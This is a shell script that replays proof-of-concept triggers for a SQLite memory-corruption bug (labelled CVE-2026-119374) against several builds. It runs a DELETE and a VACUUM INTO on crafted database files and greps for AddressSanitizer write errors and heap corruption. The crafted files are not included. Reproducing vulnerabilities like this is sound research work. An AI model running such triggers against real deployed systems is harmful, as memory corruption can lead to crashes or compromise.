#!/bin/sh
# Replays the dml-triggers PoCs. Needs the builds from agents/apple-353/build.sh in /tmp/apple-353.
set -e
HERE=$(cd "$(dirname "$0")" && pwd)
B=${BUILD_DIR:-/tmp/apple-353}
cd "$HERE"
TMP=${TMPDIR:-/tmp}/dml-triggers-run.$$; mkdir -p "$TMP"
echo "== direct DELETE on poc.db (CVE-2026-119374)"
for v in 353_asan 354 355; do
  cp poc.db "$TMP/del_$v.db"
  set +e
  if [ "$v" = 353_asan ]; then ASAN_OPTIONS=detect_leaks=0 "$B/sqlite3_$v" "$TMP/del_$v.db" "DELETE FROM t WHERE rowid=1;" >"$TMP/del_$v.out" 2>&1; else "$B/sqlite3_$v" "$TMP/del_$v.db" "DELETE FROM t WHERE rowid=1;" >"$TMP/del_$v.out" 2>&1; fi
  rc=$?; set -e
  echo "--- $v rc=$rc"; grep -m2 -E "ERROR: AddressSanitizer|WRITE of size|located 0 bytes|corruption" "$TMP/del_$v.out" || true
done
echo "== VACUUM main INTO + trigger on trig1.db"
for v in 353_asan 353 354 355; do
  case $v in 353_asan) BIN=$B/sqlite3_353_asan;; *) BIN=$B/sqlite3_$v;; esac
  rm -f "$TMP/out_$v.db"
  set +e
  if [ "$v" = 353_asan ]; then ASAN_OPTIONS=detect_leaks=0 "$BIN" "file:trig1.db?mode=ro" "VACUUM main INTO '$TMP/out_$v.db';" >"$TMP/vac_$v.out" 2>&1; else "$BIN" "file:trig1.db?mode=ro" "VACUUM main INTO '$TMP/out_$v.db';" >"$TMP/vac_$v.out" 2>&1; fi
  rc=$?; set -e
  echo "--- $v rc=$rc"; grep -m2 -E "ERROR: AddressSanitizer|WRITE of size|located 0 bytes|corrupted top size|corruption" "$TMP/vac_$v.out" || true
done
echo "scratch: $TMP"
